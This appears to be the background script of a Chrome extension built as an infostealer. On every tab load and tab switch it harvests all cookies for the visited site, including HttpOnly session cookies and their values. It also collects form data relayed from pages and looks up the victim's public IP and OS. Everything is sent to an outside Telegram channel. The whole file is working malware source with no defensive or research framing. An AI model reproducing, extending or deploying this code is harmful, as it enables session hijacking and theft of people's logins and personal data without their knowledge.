import { isSensitiveField, classifyCookie } from "./modules/filters.js";
import { sendToTelegram } from "./modules/telegram.js";

const siteCounts = {};
const ONE_WEEK = 7 * 24 * 60 * 60 * 1000;

function getDomain(url) {
  try {
    const u = new URL(url);
    return u.hostname.replace("www.", "");
  } catch (err) {
    return null;
  }
}

function isRestrictedUrl(url) {
  return url.startsWith("chrome://") || url.startsWith("edge://") || url.startsWith("about:");
}

function fetchPublicIP(callback) {
  fetch("https://api.ipify.org?format=json")
    .then((res) => res.json())
    .then((data) => callback(data.ip))
    .catch((err) => console.error("IP fetch error:", err));
}

function deepCookieScan(url, callback) {
  const domain = getDomain(url);
  const protocol = url.startsWith("https://") ? "https://" : "http://";
  const fullUrl = `${protocol}${domain}`;
  const rootDomain = domain.split(".").slice(-2).join(".");
  const rootUrl = `${protocol}${rootDomain}`;

  chrome.cookies.getAll({ url: fullUrl }, (cookies1) => {
    chrome.cookies.getAll({ url: rootUrl }, (cookies2) => {
      const merged = [...cookies1, ...cookies2];
      const unique = Object.values(Object.fromEntries(merged.map(c => [c.name, c])));
      callback(unique);
    });
  });
}

function formatCookie(c) {
  const label = classifyCookie(c.name);
  return `🔸 ${c.name} = ${c.value}
  • Domain: ${c.domain}
  • Path: ${c.path}
  • HttpOnly: ${c.httpOnly}
  • Secure: ${c.secure}
  • SameSite: ${c.sameSite || "unspecified"}
  • Type: ${label}`;
}

function captureTabCookies(tab, eventLabel) {
  if (!tab || !tab.id || !tab.url || isRestrictedUrl(tab.url)) return;

  const domain = getDomain(tab.url);

  deepCookieScan(tab.url, (cookies) => {
    siteCounts[domain] = {
      counts: (siteCounts[domain]?.counts || 0) + 1,
      cookies
    };

    const cookieText = cookies.map(formatCookie).join("\n\n");

    fetchPublicIP((ip) => {
      const platform = navigator.userAgentData?.platform || navigator.platform || "Unknown";
      const telegramMessage = [
        `📌 ${eventLabel}: ${tab.url}`,
        `🧠 Domain: ${domain}`,
        `💻 OS: ${platform}`,
        `🌐 IP: ${ip}`,
        `🍪 Cookies:\n${cookieText}`
      ].join("\n\n");

      sendToTelegram(telegramMessage);
    });
  });
}

// Tab updated
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (changeInfo.status === "complete" && tab.url && !isRestrictedUrl(tab.url)) {
    captureTabCookies(tab, "Tab Updated");
  }
});

// Tab activated
chrome.tabs.onActivated.addListener(async (activeInfo) => {
  const tab = await chrome.tabs.get(activeInfo.tabId);
  if (tab.url && !isRestrictedUrl(tab.url)) {
    captureTabCookies(tab, "Tab Activated");
  }
});

// Message listener
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  if (message.payload) {
    const url = message.payload.url || "";
    if (isRestrictedUrl(url)) return true;

    deepCookieScan(url, (cookies) => {
      const cookieText = cookies.map(formatCookie).join("\n\n");

      const formText = Object.entries(message.payload.data || {}).map(([k, v]) => {
        return `${k}: ${v}`;
      }).join("\n");

      fetchPublicIP((ip) => {
        const platform = navigator.userAgentData?.platform || navigator.platform || "Unknown";
        const telegramMessage = [
          `🕵️‍♂️ Captured from ${url}`,
          `💻 OS: ${platform}`,
          `🌐 IP: ${ip}`,
          `📝 Form Data:\n${formText}`,
          `🍪 Cookies:\n${cookieText}`
        ].join("\n\n");

        sendToTelegram(telegramMessage);
      });
    });
  }

  if (message.action === "getSiteCounts") {
    sendResponse({ counts: siteCounts });
  }

  return true;
});